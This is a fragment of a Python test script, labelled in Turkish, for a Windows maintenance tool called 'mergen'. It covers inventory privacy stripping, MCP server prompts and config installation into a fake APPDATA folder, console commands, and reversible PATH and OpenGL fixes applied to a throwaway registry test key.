_inv = {"collected": "2026-12-07T10:00:00", "computer": "PC1", "user": "ali", "domain": None, "manufacturer": "X",
        "model": "M", "serial": "S123", "uuid": "U", "cpu": "C", "memory_modules": [{"size_gb": 8}],
        "gpus": [{"name": "G"}], "disks": [{"model": "D", "size_gb": 512, "serial": "DS"}],
        "network": [{"name": "N", "mac": "AA-BB", "ipv4": ["10.0.0.2"]}], "bitlocker": {"C:": "on"},
        "secure_boot": True, "product_key": "*****-ABCDE", "software": [{"name": "a"}, {"name": "b"}]}
_st = INV.strip(_inv)
check("envanter: kişisel alanlar çıkar", _st["serial"] is None and _st["computer"] is None and
      _st["network"][0]["mac"] is None and _st["disks"][0]["serial"] is None and _st["product_key"] is None
      and _st["model"] == "M" and _inv["serial"] == "S123")
_f = INV.flat(_st)
check("envanter: düz satır", _f["software_count"] == 2 and _f["memory_modules"] == 1 and _f["macs"] == ""
      and _f["bitlocker"] == "C: on" and _f["secure_boot"] == "on" and list(_f) == INV.CSV_COLS)
_cp = os.path.join(os.environ["MERGEN_DATA_DIR"], "inv.csv")
INV.write(_cp, _st, append=True)
INV.write(_cp, _st, append=True)
with open(_cp, encoding="utf-8-sig") as _fh:
    _rows = _fh.read().strip().splitlines()
check("envanter: CSV ekleme (tek başlık)", len(_rows) == 3 and _rows[0].startswith("collected,"))
check("envanter: HTML", "<table>" in INV.to_html(_st) and "S123" not in INV.to_html(_st))
check("destek paketi: maskeleme", CLI2._it._mask(r"C:\Users\ali\x ali PC1", [r"C:\Users\ali", "ali", "PC1"]) ==
      r"<…>\x <…> <…>")
# MCP: araçlar ve prompt'lar
_tl = {x["name"]: x for x in MCP2.tool_list()}
check("MCP: envanter / destek paketi araçları", "inventory" in _tl and "support_bundle" in _tl
      and not _tl["support_bundle"]["annotations"]["readOnlyHint"]
      and not _tl["support_bundle"]["annotations"]["destructiveHint"])
_r = MCP2.handle({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
check("MCP: prompts yeteneği", "prompts" in _r["result"]["capabilities"])
_r = MCP2.handle({"jsonrpc": "2.0", "id": 2, "method": "prompts/list"})
check("MCP: prompt listesi", {"checkup", "slow_pc", "no_internet", "something_broken", "inventory_report"}
      <= {x["name"] for x in _r["result"]["prompts"]})
_r = MCP2.handle({"jsonrpc": "2.0", "id": 3, "method": "prompts/get",
                  "params": {"name": "something_broken", "arguments": {"topic": "printer"}}})
check("MCP: prompt içeriği", "printer" in _r["result"]["messages"][0]["content"]["text"])
check("MCP: bilinmeyen prompt", "error" in MCP2.handle({"jsonrpc": "2.0", "id": 4, "method": "prompts/get",
                                                        "params": {"name": "yok"}}))
check("MCP: prompt'lar gerçek araçları anar", all(any(n in fn({"topic": "x"}) for n in MCP2.TOOLS)
                                                   for _d, _a, fn in MCP2.PROMPTS.values()))
# MCP kurulumu: sahte APPDATA'da Claude Desktop dosyası (gerçek dosyaya dokunulmaz)
_old_appdata = os.environ.get("APPDATA")
_fake = os.path.join(os.environ["MERGEN_DATA_DIR"], "appdata")
os.makedirs(os.path.join(_fake, "Claude"))
_cfg = os.path.join(_fake, "Claude", "claude_desktop_config.json")
with open(_cfg, "w", encoding="utf-8") as _fh:
    json.dump({"mcpServers": {"other": {"command": "x"}}, "theme": "dark"}, _fh)
os.environ["APPDATA"] = _fake
try:
    _e = MS.server_entry()
    check("MCP kurulumu: komut", os.path.exists(_e["command"]) and "mergen.mcp" in " ".join(_e["args"]))
    check("MCP kurulumu: durum", MS.desktop_status()["state"] == "absent" and MS.desktop_status()["path"] == _cfg)
    MS.desktop_apply()
    with open(_cfg, encoding="utf-8") as _fh:
        _d = json.load(_fh)
    check("MCP kurulumu: yazar, diğerlerini korur, yedek alır", _d["mcpServers"]["mergen"] == _e and
          _d["mcpServers"]["other"] == {"command": "x"} and _d["theme"] == "dark" and os.path.exists(_cfg + ".bak-mergen"))
    check("MCP kurulumu: zaten ekli", MS.desktop_status()["state"] == "same")
    check("MCP kurulumu: karşılaştırma", MS.compare({"command": "a", "args": []}, {"command": "b", "args": []}) ==
          "different" and MS.compare(None, _e) == "absent")
    with open(_cfg, "w", encoding="utf-8") as _fh:
        _fh.write("{bozuk")
    check("MCP kurulumu: bozuk dosyaya dokunmaz", MS.desktop_status()["state"] == "broken"
          and _raises(MS.desktop_apply, ValueError))
    check("MCP kurulumu: Claude Code komutu", MS.code_add_argv(_e)[:5] == ["claude", "mcp", "add", "--scope", "user"]
          and "--" in MS.code_add_argv(_e))
finally:
    if _old_appdata is None:
        os.environ.pop("APPDATA", None)
    else:
        os.environ["APPDATA"] = _old_appdata
# konsol çekmecesi
w.open_page("doctor", "hogs")
_c = w.toggle_console()
app.processEvents()
check("konsol açılır", not _c.isHidden() and _c.page_cmd.text() == "mergen hogs")
check("konsol: CLI karşılığını kopyala", w.copy_cli() == "mergen hogs")
_c.run("version")
for _ in range(100):
    app.processEvents()
    if not _c.busy:
        break
    time.sleep(0.02)
check("konsol: komut çalışır", "mergen " in _c.out.toPlainText().splitlines()[-1] and not _c.busy)
_c.run("watch --interval 0.5")
time.sleep(0.8)
app.processEvents()
_c.stop()
for _ in range(100):
    app.processEvents()
    if not _c.busy:
        break
    time.sleep(0.02)
check("konsol: akış durdurulur", not _c.busy and '"cpu"' in _c.out.toPlainText())
_c.run("open programs")
check("konsol: open pencerede sekme açar", w.current == "programs" and not _c.busy)
_c.run("clear")
check("konsol: clear", _c.out.toPlainText() == "")
check("palet: konsol ve MCP eylemleri", {"console", "mcp"} <= {i["key"] for i in w.palette_items() if i["kind"] == "action"})
w.toggle_console()
check("konsol kapanır", _c.isHidden())
_md = w.show_mcp_setup()
app.processEvents()
check("MCP penceresi açılır (yazmadan)", _md.isVisible() and set(_md.boxes) == {"desktop", "code"})
_md.reject()
w.show_page("system")

print("sysfix + onedrive junction + geliştirici önbelleği (sahte kayıt defteri / geçici klasör)")
import winreg as _wr  # noqa: E402
from mergen.collect import cleanup as _cl, sysfix as _sf  # noqa: E402
from mergen.winutil import onedrive as _od  # noqa: E402
from mergen import cli as _cli_mod  # noqa: E402

check("onedrive: {24D89E24} Belgeler takma adı ekli",
      "{24D89E24-2F19-4534-9DDE-6A6671FBB8FE}" in _od.ALIASES["Personal"])
_jbase = tempfile.mkdtemp(prefix="mergen_junc_", dir=TMP)
_jsrc, _jdst = os.path.join(_jbase, "old_docs"), os.path.join(_jbase, "new_docs")
os.makedirs(_jsrc)
os.makedirs(_jdst)
_jr = _od.create_junction(_jsrc, _jdst)
check("onedrive: NTFS junction oluşturulur", _jr["ok"] and os.path.isdir(_jsrc))
_test_env = r"Software\mergen-test\Env"
_test_undo = os.path.join(TMP, "sysfix-undo-test.json")
try:
    with _wr.CreateKey(_wr.HKEY_CURRENT_USER, _test_env) as _k:
        _wr.SetValueEx(_k, "GALLIUM_DRIVER", 0, _wr.REG_SZ, "llvmpipe")
        _wr.SetValueEx(_k, "QT_OPENGL_DLL", 0, _wr.REG_SZ, "opengl32.dll")
        _wr.SetValueEx(_k, "Path", 0, _wr.REG_EXPAND_SZ, f"{TMP};{TMP};C:\\mergen_nonexistent_dir_xyz")
    check("sysfix: yazılımsal OpenGL yakalar", len(_sf.find_sw_opengl(_test_env)) == 2)
    _dp = _sf.find_dead_path(_test_env)
    check("sysfix: ölü ve tekrarlı PATH yakalar", len(_dp["dead"]) == 1 and len(_dp["dups"]) == 1 and len(_dp["kept"]) == 1)
    _r1 = _sf.fix_sw_opengl(_test_env, _test_undo, broadcast=False)
    _r2 = _sf.fix_dead_path(_test_env, _test_undo, broadcast=False)
    check("sysfix: OpenGL + PATH temizlenir", _r1["ok"] and _r2["ok"] and not _sf.find_sw_opengl(_test_env)
          and not _sf.find_dead_path(_test_env)["dead"])
    _restored = _sf.undo_env(_test_env, _test_undo, broadcast=False)
    check("sysfix: undo geri yükler", _restored == 3 and len(_sf.find_sw_opengl(_test_env)) == 2)
finally:
    try:
        _wr.DeleteKey(_wr.HKEY_CURRENT_USER, _test_env)
    except OSError:
        pass
check("sysfix: bios_advice Monster/Clevo tanır", "Monster" in _sf.bios_advice({"pc_model": "ABRA A5 V17.2"}))
check("sysfix: sysrepair betiği üretir", "RestoreHealth" in _sf.sysrepair_script("all") and "sfc.exe" in _sf.sysrepair_script("sfc")
      and "winsock" in _sf.sysrepair_script("network"))
check("cleanup: geliştirici önbellekleri kayıtlı", {"dev_pip", "dev_uv", "dev_npm", "dev_nuget", "dev_cargo"} <= {c["key"] for c in _cl.categories()})
_rc_sr, _out_sr = _cli_mod.run(["sysrepair", "all"])
check("cli: sysrepair --yes olmadan onay ister", _rc_sr == _cli_mod.NEEDS_YES and "DISM.exe" in _out_sr)
_rc_fs, _out_fs = _cli_mod.run(["fix-safe", "--json"])
check("cli: fix-safe --json çalışır", _rc_fs == 0 and '"applied"' in _out_fs)
w.set_ui_mode("it")
check("ui_mode: IT profili çalışır", __import__("mergen.nav", fromlist=["mode"]).mode() == "it")
w.set_ui_mode("expert")
check("titlebar: hızlı geçiş (Ctrl+K) düğmesi var", hasattr(w.titlebar, "btn_palette"))

print()
if fails:
    print(f"{len(fails)} HATA")
    sys.exit(1)
print("hepsi tamam")
